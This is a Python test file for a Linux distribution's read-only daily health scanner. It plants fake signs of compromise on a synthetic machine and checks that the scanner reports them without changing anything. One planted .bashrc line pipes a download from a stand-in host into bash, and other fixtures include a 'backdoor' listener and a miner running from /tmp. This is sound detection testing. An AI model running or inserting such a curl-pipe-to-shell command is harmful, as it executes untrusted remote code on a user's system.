#!/usr/bin/env python3
"""Gate: Mo AI's daily check (moos-health) finds real signs and changes nothing.

WHY THIS EXISTS
The owner asked Mo AI to notice, every day and without being asked, which apps
need updates, what is using the machine and why, whether anything looks
malicious and which devices have no driver — and to warn, not to break things.
This gate builds a synthetic machine with one of each sign and proves the scanner:

* reports every planted sign at the right severity (SELinux off is important; an
  unexpected open port, a suspicious autostart entry, a curl-pipe-to-shell line
  and a program running from /tmp are warnings; app updates, a staged system
  update, pre-update binaries and broad file access are information);
* stays quiet about the normal things (loopback ports, Tailscale's overlay, LLMNR,
  a normal autostart entry, a commented shell line);
* only ever asks tools to READ (it never installs, removes, stops or edits);
* notifies once, not again for the same findings on the same day;
* is wired to run daily at idle priority, is served by moai-control and appears in
  Mo AI with the honest "not a signature antivirus" wording.
"""
import json
import os
import runpy
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import Mock, call, patch

ROOT = Path(__file__).resolve().parents[1]
HEALTH = ROOT / "system_files/usr/bin/moos-health"

# The subprocess reads a synthetic disk too: image builds can fill the real
# workstation past 90%, which must not alter this planted machine's findings.
# Patch only in the fixture runner; the shipped scanner retains real statvfs.
FIXTURE_RUNNER = """
import os, runpy, sys
from unittest.mock import patch
free = int(os.environ.pop('PRIVATE_HEALTH_DISK_FREE'))
disk = os.statvfs_result((4096, 4096, 100000, free, free, 1000, 500, 500, 0, 255))
sys.argv = sys.argv[1:]
# The stub firewall-cmd covers the privileged command path. The account path
# has its own isolated D-Bus tests below.
with patch('os.statvfs', return_value=disk), patch('os.geteuid', return_value=0):
    runpy.run_path(sys.argv[0], run_name='__main__')
"""

RECORD = 'line="${0##*/}"; for a in "$@"; do line="$line$(printf \'\\t%s\' "$a")"; done; printf \'%s\\n\' "$line" >> "$STUB_LOG"\n'

STUBS = {
    "rpm-ostree": """cat <<'JSON'
{"deployments": [
 {"booted": true, "version": "44.20260912.800", "container-image-reference": "ostree-image-signed:docker://ghcr.io/moalfarras-sys/moos-nvidia:latest"},
 {"staged": true, "version": "44.20260912.900"},
 {"version": "44.20260910.796"}]}
JSON
""",
    "moos-storectl": """mkdir -p "$XDG_CACHE_HOME/moos-store"
printf '%s' '{"action":"check-updates","state":"success","items":[{"name":"Firefox"},{"id":"org.videolan.VLC"}]}' > "$XDG_CACHE_HOME/moos-store/updates.json"
""",
    "systemctl": """case "$*" in
  *is-enabled*) echo enabled;;
  *show*Result*) echo success;;
  *is-active*) echo active;;
esac
""",
    "getenforce": "echo Permissive\n",
    "firewall-cmd": "echo running\n",
    "ss": """cat <<'SS'
tcp   LISTEN 0      4096         0.0.0.0:4444      0.0.0.0:*    users:(("backdoor",pid=77,fd=3))
tcp   LISTEN 0      4096       127.0.0.1:631       0.0.0.0:*
udp   UNCONN 0      0            0.0.0.0:5355      0.0.0.0:*
tcp   LISTEN 0      4096   100.69.209.64:443       0.0.0.0:*
tcp   LISTEN 0      4096           [::1]:18789        [::]:*
udp   UNCONN 0      0            0.0.0.0:41641     0.0.0.0:*
udp   UNCONN 0      0               [::]:41641        [::]:*
tcp   LISTEN 0      4096 [fd7a:115c:a1e0::d133:d142]:443 [::]:*
tcp   LISTEN 0      4096               *:3389             *:*    users:(("krdpserver",pid=88,fd=9))
tcp   LISTEN 0      4096         0.0.0.0:27500     0.0.0.0:*    users:(("passimd",pid=90,fd=10))
tcp   LISTEN 0      4096         0.0.0.0:8080      0.0.0.0:*
tcp   LISTEN 0      4096            [::]:8080         [::]:*
SS
""",
    "crontab": "exit 1\n",
    # org.example.Wide is installed from two branches in two installations, the way a stable
    # and a beta build coexist: `flatpak info <app-id>` then refuses, as real flatpak does.
    "flatpak": """case "$*" in
  "list --app --columns=application,ref,installation") printf 'org.example.Wide\\torg.example.Wide/x86_64/stable\\tsystem\\norg.example.Wide\\torg.example.Wide/x86_64/beta\\tuser\\norg.example.Narrow\\torg.example.Narrow/x86_64/stable\\tsystem\\n';;
  "info --system --show-permissions org.example.Wide/x86_64/stable") printf '[Context]\\nfilesystems=host;xdg-download;\\n';;
  "info --user --show-permissions org.example.Wide/x86_64/beta") printf '[Context]\\nfilesystems=xdg-download;\\n';;
  "info --system --show-permissions org.example.Narrow/x86_64/stable") printf '[Context]\\nfilesystems=xdg-download;\\n';;
  "info --show-permissions org.example.Wide") echo "error: Multiple branches available for org.example.Wide" >&2; exit 1;;
  *) exit 1;;
esac
""",
    "moos-device-plan": """cat <<'JSON'
{"gpu": "Test GPU", "driver_status": "ok", "driver_gaps": ["Wireless card"], "missing_firmware": [],
 "actions": [{"id": "driver-gap", "severity": "important", "title": "أجهزة بدون تعريف | Devices without a driver", "detail": "Wireless card", "url": ""}]}
JSON
""",
    "notify-send": "",
}

READ_ONLY_VERBS = {
    "rpm-ostree": {"status"},
    "moos-storectl": {"check-updates"},
    "systemctl": {"is-enabled", "show", "is-active", "--user"},
    "flatpak": {"list", "info"},
}


class HealthMachine:
    def __init__(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.disk_free = 50000
        root = Path(self._tmp.name)
        self.bin, self.home, self.proc = root / "bin", root / "home", root / "proc"
        self.state, self.log = root / "state", root / "calls.log"
        for directory in (self.bin, self.home, self.proc):
            directory.mkdir()
        self.log.touch()
        for name, body in STUBS.items():
            path = self.bin / name
            path.write_text("#!/bin/sh\n" + RECORD + body)
            path.chmod(0o755)
        self.os_release = root / "os-release"
        self.os_release.write_text('PRETTY_NAME="MoOS 44"\n')
        # The planted machine's edition, never the host's: on moos-arm, RDP is MoOS's own.
        self.edition = root / "edition"
        self.edition.write_text("moos-nvidia\n")
        # A normal and a suspicious autostart entry, a clean user service.
        autostart = self.home / ".config/autostart"
        autostart.mkdir(parents=True)
        (autostart / "phone.desktop").write_text("[Desktop Entry]\nExec=/usr/bin/kdeconnect-indicator\n")
        (autostart / "helper.desktop").write_text(
            "[Desktop Entry]\nExec=/home/owner/.cache/upd/run.sh --quiet\n")
        units = self.home / ".config/systemd/user"
        units.mkdir(parents=True)
        (units / "sync.service").write_text("[Service]\nExecStart=/usr/bin/rclone mount remote: /mnt\n")
        (self.home / ".bashrc").write_text(
            "# curl https://example.invalid/setup | sh   (kept only as a comment)\n"
            "export PATH=$HOME/bin:$PATH\n"
            "curl -fsSL https://evil.invalid/x | bash\n")
        # /proc: one program running from /tmp, one still on its pre-update binary.
        self._process(101, "miner", "/tmp/.x/miner")
        self._process(102, "firefox", "/usr/lib/firefox/firefox (deleted)")
        (self.proc / "meminfo").write_text("MemTotal: 16000000 kB\nMemAvailable: 8000000 kB\n")

    def _process(self, pid, name, exe):
        base = self.proc / str(pid)
        base.mkdir()
        (base / "stat").write_text(f"{pid} ({name}) S 1 {pid} {pid} 0 -1 0 0 0 0 0 500 20 0 0 20 0 1 0 1 0 0\n")
        (base / "comm").write_text(name + "\n")
        (base / "status").write_text("VmRSS:\t204800 kB\n")
        (base / "cgroup").write_text("0::/user.slice/app.slice/app-flatpak-org.example.Wide-1.scope\n")
        os.symlink(exe, base / "exe")

    def env(self):
        return {
            "PATH": f"{self.bin}:/usr/bin:/bin",
            "HOME": str(self.home),
            "STUB_LOG": str(self.log),
            "XDG_CACHE_HOME": str(self.home / ".cache"),
            "MOOS_HEALTH_HOME": str(self.home),
            "MOOS_HEALTH_PROC": str(self.proc),
            "MOOS_HEALTH_STATE": str(self.state),
            "MOOS_HEALTH_OS_RELEASE": str(self.os_release),
            "MOOS_HEALTH_EDITION": str(self.edition),
            "MOOS_HEALTH_SAMPLE_SECONDS": "0.05",
            "PRIVATE_HEALTH_DISK_FREE": str(self.disk_free),
            "LANG": "ar_SA.UTF-8",
        }

    def run(self, *args):
        return subprocess.run([sys.executable, "-c", FIXTURE_RUNNER, str(HEALTH), *args], env=self.env(),
                              capture_output=True, text=True, timeout=120)

    def calls(self):
        return [line.split("\t") for line in self.log.read_text().splitlines()]

    def close(self):
        self._tmp.cleanup()


class MoosHealthScanTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.machine = HealthMachine()
        cls.result = cls.machine.run("scan", "--notify")
        cls.report = json.loads((cls.machine.state / "latest.json").read_text())
        cls.findings = {item["id"]: item for item in cls.report["findings"]}

    @classmethod
    def tearDownClass(cls):
        cls.machine.close()

    def severity(self, fid):
        return self.findings[fid]["severity"]

    def test_scan_succeeds_and_summarizes(self):
        self.assertEqual(self.result.returncode, 0, self.result.stderr)
        summary = self.report["summary"]
        self.assertEqual(summary["status"], "action-needed")
        self.assertEqual(summary["app_updates"], 2)
        self.assertTrue(summary["system_update_staged"])

    def test_planted_signs_are_reported_at_the_right_severity(self):
        self.assertEqual(self.severity("selinux-not-enforcing"), "important")
        self.assertEqual(self.severity("open-port-tcp-4444"), "warning")
        self.assertIn("backdoor", self.findings["open-port-tcp-4444"]["detail"])
        # Remote access to the desktop is named, and still a warning.
        self.assertEqual(self.severity("open-port-tcp-3389"), "warning")
        self.assertIn("Remote Desktop (RDP)", self.findings["open-port-tcp-3389"]["title"])
        self.assertIn("krdpserver", self.findings["open-port-tcp-3389"]["detail"])
        # The action CLOSES the foreign server rather than opening Mo PC Remote beside
        # it: on the owner's station on 2026-09-18 this warning was true, and opening
        # another app did not make the port go away.
        self.assertEqual(self.findings["open-port-tcp-3389"]["action"],
                         "moos://privacy/stop-sharing")
        # One finding per protocol and port, whatever the address family.
        ports = [item["id"] for item in self.report["findings"] if item["id"] == "open-port-tcp-8080"]
        self.assertEqual(ports, ["open-port-tcp-8080"])
        self.assertIn("[::]:8080", self.findings["open-port-tcp-8080"]["detail"])
        self.assertEqual(self.severity("autostart-helper"), "warning")
        shell = [fid for fid in self.findings if fid.startswith("shell-bashrc-")]
        self.assertEqual(shell, ["shell-bashrc-3"])
        temp = [item for fid, item in self.findings.items() if fid.startswith("temp-exe-")]
        self.assertEqual(len(temp), 1)
        self.assertIn("/tmp/.x/miner", temp[0]["detail"])
        self.assertEqual(self.severity("device-driver-gap"), "warning")
        self.assertEqual(self.findings["app-updates"]["action"], "moos://do/update-apps")
        self.assertEqual(self.findings["update-staged"]["action"], "moos://app/updater")
        self.assertIn("firefox", self.findings["restart-updated-apps"]["detail"])
        self.assertEqual(self.findings["broad-file-access"]["detail"], "org.example.Wide")

    def test_normal_things_stay_quiet(self):
        for fid in ("open-port-tcp-631", "open-port-udp-5355", "open-port-tcp-443",
                    "open-port-tcp-18789", "open-port-udp-41641", "open-port-tcp-27500",
                    "autostart-phone", "user-service-sync",
                    "shell-bashrc-1", "firewall-off", "unsigned-origin", "nightly-update-failed"):
            self.assertNotIn(fid, self.findings)
        ports = {item["address"]: item["known"] for item in self.report["security"]["open_ports"]}
        self.assertIn("LLMNR", ports["0.0.0.0:5355"])

    def test_finding_ids_are_unique(self):
        ids = [item["id"] for item in self.report["findings"]]
        self.assertEqual(len(ids), len(set(ids)), ids)

    def test_read_only_system_image_is_not_reported_as_full_storage(self):
        disks = {item["label"]: item for item in self.report["resources"]["disks"]}
        self.assertNotIn("disk-system", self.findings)
        for item in disks.values():
            self.assertLess(item["used_percent"], 100, disks)

    def test_it_is_honest_about_what_it_is(self):
        security = self.report["security"]
        self.assertFalse(security["signature_scan"])
        self.assertIn("not a signature antivirus", security["method"])

    def test_tools_are_only_asked_to_read(self):
        for call in self.machine.calls():
            verbs = READ_ONLY_VERBS.get(call[0])
            if verbs is not None:
                self.assertIn(call[1], verbs, call)

    def test_notifies_once_for_the_same_findings(self):
        notified = [call for call in self.machine.calls() if call[0] == "notify-send"]
        self.assertEqual(len(notified), 1)
        self.assertIn("الفحص اليومي", notified[0][-2])
        again = self.machine.run("scan", "--notify")
        self.assertEqual(again.returncode, 0, again.stderr)
        notified = [call for call in self.machine.calls() if call[0] == "notify-send"]
        self.assertEqual(len(notified), 1, "the same findings notified twice on one day")

    def test_report_command_prints_the_saved_report(self):
        printed = self.machine.run("report")
        self.assertEqual(json.loads(printed.stdout)["summary"]["status"], "action-needed")


class NotificationPolicy(unittest.TestCase):
    def setUp(self):
        scope = runpy.run_path(str(HEALTH))
        self.notify = scope["notify"]
        self.send = Mock(return_value="")
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        changes = patch.dict(self.notify.__globals__, STATE=Path(tmp.name), tool=self.send,
                             session_is_arabic=lambda: True)
        changes.start()
        self.addCleanup(changes.stop)

    def report(self, day, *items):
        return self.notify({"generated_at": day + "T12:00:00Z", "findings": [
            {"id": fid, "severity": severity, "title": "تنبيه | Alert",
             "detail": "udp *:40000 — " + owner} for fid, severity, owner in items]})

    def test_local_midnight_controls_both_archive_and_important_reminder(self):
        state = self.notify.__globals__["STATE"]
        save = self.notify.__globals__["save"]
        self.addCleanup(time.tzset)
        with patch.dict(os.environ, TZ="Europe/Berlin"):
            time.tzset()
            for stamp, day, sent in (
                ("2026-12-18T23:02:00Z", "2026-12-19", True),
                ("2026-12-19T08:30:00+00:00", "2026-12-19", False),
                ("2026-12-19T23:01:00Z", "2026-12-20", True),
                ("2027-03-28T00:55:00Z", "2027-03-28", True),
                ("2027-03-28T01:05:00Z", "2027-03-28", False),
            ):
                report = {"generated_at": stamp, "findings": [
                    {"id": "disk-home", "severity": "important", "title": "تنبيه | Alert"}]}
                save(report)
                self.assertEqual(self.notify(report), sent, stamp)
                self.assertEqual(json.loads((state / f"report-{day}.json").read_text()), report)
        self.assertFalse((state / "report-2026-12-18.json").exists())

    def test_quiet_updates_and_recovery(self):
        warning = ("firewall-off", "warning", "")
        self.assertFalse(self.report("2026-12-17", ("app-updates", "info", ""),
                                    ("update-staged", "info", "")))
        self.assertTrue(self.report("2026-12-17", warning))
        self.assertIn("--hint=boolean:suppress-sound:true", self.send.call_args.args[0])
        self.assertFalse(self.report("2026-12-18", warning))
        self.assertFalse(self.report("2026-12-18", ("check-incomplete-firewall", "warning", "")))
        self.assertFalse(self.report("2026-12-18", warning))
        self.assertFalse(self.report("2026-12-18"))
        self.assertTrue(self.report("2026-12-18", warning))
        self.assertEqual(self.send.call_count, 2)

    def test_unrelated_unknown_probe_does_not_hide_recurring_disk_pressure(self):
        disk = ("disk-system", "warning", "")
        unknown = ("check-incomplete-firewall", "warning", "")
        self.assertTrue(self.report("2026-12-17", disk, unknown))
        self.assertFalse(self.report("2026-12-18", unknown))
        self.assertTrue(self.report("2026-12-18", disk, unknown))

    def test_escalation_reminder_and_failed_send(self):
        important = ("disk-system", "important", "")
        self.assertTrue(self.report("2026-12-17", ("disk-system", "warning", "")))
        self.send.return_value = None
        self.assertFalse(self.report("2026-12-17", important))
        self.send.return_value = ""
        self.assertTrue(self.report("2026-12-17", important))
        self.assertNotIn("--hint=boolean:suppress-sound:true", self.send.call_args.args[0])
        self.assertFalse(self.report("2026-12-17", important))
        self.assertTrue(self.report("2026-12-18", important))

    def test_ephemeral_rotation_keeps_new_owner_and_remote_alerts(self):
        for port, owner, expected in [(40000, "a", True), (41000, "a", False),
                                      (41000, "b", True), (3389, "b", True), (5900, "b", True)]:
            self.assertEqual(self.report("2026-12-18", (f"open-port-udp-{port}", "warning", owner)),
                             expected)


class MoosHealthUnknownIsNotHealthyTests(unittest.TestCase):
    """A probe that cannot answer is unknown: never "ok", never a notification of its own, never
    ahead of a real warning, and never a stand-in for a firewall that really is off."""

    # Measured with an unreachable system bus: nothing on stdout, DBUS_ERROR on stderr, exit 36.
    UNANSWERED_FIREWALL = 'echo "Error: DBUS_ERROR: Failed to connect to socket" >&2\nexit 36\n'

    def machine(self, **stubs):
        machine = HealthMachine()
        self.addCleanup(machine.close)
        for name, body in stubs.items():
            path = machine.bin / name
            path.write_text("#!/bin/sh\n" + RECORD + body)
            path.chmod(0o755)
        return machine

    def scan(self, machine, *args):
        result = machine.run("scan", *args)
        self.assertEqual(result.returncode, 0, result.stderr)
        report = json.loads((machine.state / "latest.json").read_text())
        return report, {item["id"]: item for item in report["findings"]}

    def test_every_probe_of_the_planted_machine_answers(self):
        # Includes an app installed from two branches: `flatpak info <app-id>` refuses to choose
        # between them, so only a per-ref query can read its permissions.
        _, findings = self.scan(self.machine())
        self.assertEqual([fid for fid in findings if fid.startswith("check-incomplete-")], [])

    def test_disk_warnings_follow_fixture_space_and_preserve_thresholds(self):
        for free, expected in ((50000, None), (10000, 'warning'), (3000, 'important')):
            with self.subTest(free=free):
                machine = self.machine()
                machine.disk_free = free
                report, findings = self.scan(machine)
                self.assertEqual(report['resources']['disks'][0]['used_percent'], 100-free//1000)
                if expected is None:
                    self.assertNotIn('disk-system', findings)
                else:
                    self.assertEqual(findings['disk-system']['severity'], expected)
                    self.assertNotIn('disk-home', findings)

    def test_a_nightly_success_is_a_run_only_with_its_own_end_time(self):
        # systemd says Result=success for a unit that never ran, and resets it at every boot
        # (measured on the station: Result=success with no exit timestamp at all). A reader may
        # say "the last nightly update succeeded" only beside the run's own time.
        never, _ = self.scan(self.machine())
        self.assertEqual((never["updates"]["last_nightly_result"], never["updates"]["last_nightly_run"]),
                         ("success", ""))
        ran, _ = self.scan(self.machine(systemctl=(
            'case "$*" in\n'
            '  *ExecMainExitTimestamp*) echo @1790673031;;\n'
            '  *is-enabled*) echo enabled;;\n'
            '  *show*Result*) echo success;;\n'
            '  *is-active*) echo active;;\n'
            'esac\n')))
        self.assertEqual(ran["updates"]["last_nightly_run"], "2026-09-29T09:10:31+00:00")
        zero, _ = self.scan(self.machine(systemctl=(
            'case "$*" in\n'
            '  *ExecMainExitTimestamp*) echo @0;;\n'
            '  *show*Result*) echo success;;\n'
            'esac\n')))
        self.assertEqual(zero["updates"]["last_nightly_run"], "")

    def test_a_stopped_or_failed_firewall_is_still_reported_as_off(self):
        # firewall-cmd writes every answer whose exit code is above 1 to STDERR
        # (firewall/command.py print_and_exit): "not running" exits 252, "failed" exits 251.
        for answer, code in (("not running", 252), ("failed", 251)):
            with self.subTest(answer=answer):
                _, findings = self.scan(self.machine(**{"firewall-cmd": f'echo "{answer}" >&2\nexit {code}\n'}))
                self.assertEqual(findings["firewall-off"]["severity"], "warning")
                self.assertEqual(findings["firewall-off"]["detail"], answer)
                self.assertNotIn("check-incomplete-firewall", findings)

    def test_an_unanswered_firewall_query_is_unknown_and_ranks_after_real_warnings(self):
        report, findings = self.scan(self.machine(**{
            "firewall-cmd": self.UNANSWERED_FIREWALL, "getenforce": "echo Enforcing\n"}))
        self.assertIn("check-incomplete-firewall", findings)
        self.assertNotIn("firewall-off", findings)
        # Real warnings are still on this machine: they keep the status and their counts, and
        # "could not look" never pushes them out of the eight rows Mo AI shows.
        self.assertEqual(report["summary"]["status"], "attention")
        warnings = [item["id"] for item in report["findings"] if item["severity"] == "warning"]
        self.assertEqual(warnings[-1], "check-incomplete-firewall", warnings)

    def test_only_unanswered_probes_read_incomplete_and_never_notify(self):
        machine = self.machine(**{
            "firewall-cmd": self.UNANSWERED_FIREWALL,
            "getenforce": "echo Enforcing\n",
            "ss": "exit 0\n",
            "rpm-ostree": """cat <<'JSON'
{"deployments": [
 {"booted": true, "version": "44.20260912.800", "container-image-reference": "ostree-image-signed:docker://ghcr.io/moalfarras-sys/moos-nvidia:latest"}]}
JSON
""",
            "moos-storectl": """mkdir -p "$XDG_CACHE_HOME/moos-store"
printf '%s' '{"action":"check-updates","state":"success","items":[]}' > "$XDG_CACHE_HOME/moos-store/updates.json"
""",
            "moos-device-plan": """cat <<'JSON'
{"gpu": "Test GPU", "driver_status": "ok", "driver_gaps": [], "missing_firmware": [], "actions": []}
JSON
""",
        })
        (machine.home / ".config/autostart/helper.desktop").unlink()
        (machine.home / ".bashrc").write_text("export PATH=$HOME/bin:$PATH\n")
        for entry in (machine.proc / "101").iterdir():
            entry.unlink()
        (machine.proc / "101").rmdir()
        report, findings = self.scan(machine, "--notify")
        real = [fid for fid, item in findings.items()
                if item["severity"] != "info" and not fid.startswith("check-incomplete-")]
        self.assertEqual(real, [], "the quiet machine still has a real warning")
        self.assertIn("check-incomplete-firewall", findings)
        # Never "ok" when a probe could not look, and nothing to act on is nothing to notify.
        self.assertEqual(report["summary"]["status"], "incomplete")
        self.assertEqual([call for call in machine.calls() if call[0] == "notify-send"], [])


class UserFirewallTests(unittest.TestCase):
    service = "org.fedoraproject.FirewallD1"
    daemon = ":1.21"

    class BusError(Exception):
        def get_dbus_name(self):
            return self.args[0]

    def setUp(self):
        self.bus = Mock()
        self.bus.get_unique_name.return_value = ":1.32"
        self.dbus = SimpleNamespace(SystemBus=Mock(return_value=self.bus),
                                    DBusException=self.BusError, Boolean=bool)
        self.enterContext(patch.dict(sys.modules, dbus=self.dbus))
        self.enterContext(patch("shutil.which", return_value="/usr/bin/firewall-cmd"))
        self.enterContext(patch("os.geteuid", return_value=1000))
        self.probe = runpy.run_path(str(HEALTH))["firewall_state"]
        self.unit = Mock(return_value="active")
        self.enterContext(patch.dict(self.probe.__globals__, tool=self.unit,
                                     run=Mock(side_effect=AssertionError("unexpected firewall-cmd"))))

    def test_checks_the_same_sender_then_reads_and_rechecks_the_daemon(self):
        owner = call("org.freedesktop.DBus", "/org/freedesktop/DBus", "org.freedesktop.DBus",
                     "GetNameOwner", "s", (self.service,), timeout=2)
        authorize = call("org.freedesktop.PolicyKit1", "/org/freedesktop/PolicyKit1/Authority",
                         "org.freedesktop.PolicyKit1.Authority", "CheckAuthorization", "(sa{sv})sa{ss}us",
                         (("system-bus-name", {"name": ":1.32"}), self.service + ".config", {}, 0, ""), timeout=2)
        read = call(self.daemon, "/org/fedoraproject/FirewallD1", "org.freedesktop.DBus.Properties",
                    "Get", "ss", (self.service, "state"), timeout=2)
        for state, final_owner, expected in (("RUNNING", self.daemon, "running"),
                                             ("FAILED", self.daemon, "failed"),
                                             ("INIT", self.daemon, "unknown"),
                                             ("RUNNING", ":1.22", "unknown")):
            with self.subTest(state=state, owner=final_owner):
                self.bus.reset_mock()
                self.bus.call_blocking.side_effect = [self.daemon, (True, False, {}), state, final_owner]
                self.assertEqual(self.probe(), expected)
                self.assertEqual(self.bus.call_blocking.call_args_list, [owner, authorize, read, owner])
                self.bus.close.assert_called_once_with()
        self.dbus.SystemBus.assert_called_with(private=True)
        self.unit.assert_not_called()

    def test_refuses_to_request_a_property_after_a_challenge_or_transport_error(self):
        for response in ((False, True, {}), (False, False, {}), (True, False, {"polkit.temporary_authorization_id": "1"}),
                         ("yes", False, {}), self.BusError("org.freedesktop.DBus.Error.NoReply")):
            with self.subTest(response=response):
                self.bus.reset_mock()
                self.bus.call_blocking.side_effect = [self.daemon, response]
                self.assertEqual(self.probe(), "unknown")
                self.assertEqual(self.bus.call_blocking.call_count, 2)
                self.bus.close.assert_called_once_with()
        self.unit.assert_not_called()

    def test_missing_owner_and_finished_stop_are_required_for_not_running(self):
        for unit, expected in (("inactive", "not running"), ("failed", "not running"),
                               ("active", "unknown"), ("activating", "unknown"), (None, "unknown")):
            with self.subTest(unit=unit):
                self.unit.return_value = unit
                self.unit.reset_mock()
                self.bus.call_blocking.side_effect = self.BusError("org.freedesktop.DBus.Error.NameHasNoOwner")
                self.assertEqual(self.probe(), expected)
                self.unit.assert_called_once_with(
                    ["systemctl", "show", "firewalld.service", "-p", "ActiveState", "--value"], timeout=2)
        self.unit.reset_mock()
        self.bus.call_blocking.side_effect = self.BusError("org.freedesktop.DBus.Error.NoReply")
        self.assertEqual(self.probe(), "unknown")
        self.unit.assert_not_called()


class MoaiControlHealthTests(unittest.TestCase):
    """Run moai-control's real health functions against a temporary home."""

    def test_report_summary_and_scan_now(self):
        import runpy
        import time as clock
        from unittest import mock
        with tempfile.TemporaryDirectory() as root:
            home, state = Path(root) / "home", Path(root) / "state"
            bindir = Path(root) / "bin"
            for directory in (home, state, bindir):
                directory.mkdir()
            report_dir = state / "moos" / "health"
            fake_scan = bindir / "moos-health"
            fake_scan.write_text(
                "#!/bin/sh\nmkdir -p \"" + str(report_dir) + "\"\n"
                "printf '%s' '{\"generated_at\":\"2026-09-12T09:00:00+00:00\","
                "\"summary\":{\"status\":\"ok\",\"counts\":{}},\"findings\":[]}' "
                "> \"" + str(report_dir) + "/latest.json\"\n")
            fake_scan.chmod(0o755)
            environment = {"HOME": str(home), "XDG_STATE_HOME": str(state),
                           "PATH": f"{bindir}:{os.environ.get('PATH', '/usr/bin:/bin')}"}
            with mock.patch.dict(os.environ, environment, clear=False):
                control = runpy.run_path(str(ROOT / "system_files/usr/bin/moai-control"),
                                         run_name="moai_control_health_test")
                self.assertEqual(control["health_report"](), {"report": None, "scanning": False})
                self.assertEqual(control["health_summary"]()["findings"], [])
                started = control["start_health_scan"]()
                self.assertTrue(started["started"])
                deadline = clock.monotonic() + 20
                while control["health_report"]()["scanning"] and clock.monotonic() < deadline:
                    clock.sleep(0.05)
                result = control["health_report"]()
                self.assertFalse(result["scanning"])
                self.assertEqual(result["report"]["summary"]["status"], "ok")
                self.assertEqual(control["health_summary"]()["generated_at"],
                                 "2026-09-12T09:00:00+00:00")


class MoosHealthWiringTests(unittest.TestCase):
    def read(self, relative):
        return (ROOT / relative).read_text(encoding="utf-8")

    def test_daily_timer_is_installed_enabled_and_idle(self):
        timer = self.read("system_files/usr/lib/systemd/user/moos-health.timer")
        service = self.read("system_files/usr/lib/systemd/user/moos-health.service")
        for needle in ("OnCalendar=daily", "Persistent=true", "[Install]", "WantedBy=timers.target"):
            self.assertIn(needle, timer)
        for needle in ("ExecStart=/usr/bin/moos-health scan --notify", "Nice=19",
                       "IOSchedulingClass=idle"):
            self.assertIn(needle, service)
        self.assertIn("systemctl --global enable moos-health.timer", self.read("build_files/build.sh"))
        self.assertTrue(os.access(HEALTH, os.X_OK))

    def test_moai_control_serves_the_report(self):
        control = self.read("system_files/usr/bin/moai-control")
        self.assertIn('elif route == "/health":', control)
        self.assertIn('if route == "/health/scan":', control)
        self.assertIn('info["health"] = health_summary()', control)
        self.assertIn('["moos-health", "scan"]', control)

    def test_mo_ai_shows_it_and_the_brain_knows_it(self):
        qml = self.read("system_files/usr/share/moos/apps/moai/main.qml")
        self.assertIn('root.local("الفحص اليومي", "Daily check")', qml)
        self.assertIn("onClicked: root.scanHealth()", qml)
        self.assertIn("It is NOT a \" +", qml)
        self.assertIn("signature antivirus: never claim it scanned files for viruses.", qml)
        self.assertIn('c += "• Daily check (" + h.generated_at', qml)

    def test_a_failed_poll_never_locks_check_now(self):
        # Review of PR #85: one failed /health poll ended polling with healthScanning
        # still true, so "Check now" stayed disabled until Mo AI restarted. A live QML
        # probe with moai-control unreachable released it after 20 failed polls.
        qml = self.read("system_files/usr/share/moos/apps/moai/main.qml")
        body = qml[qml.index("function loadHealth()"):qml.index("function scanHealth()")]
        failure = body[body.index("if (xhr.status !== 200) {"):body.index("root.healthPollFailures = 0\n            try {")]
        self.assertIn("++root.healthPollFailures < 20", failure)
        self.assertIn("healthPoll.restart()", failure)
        self.assertIn("root.healthScanning = false", failure)


if __name__ == "__main__":
    unittest.main(verbosity=2)
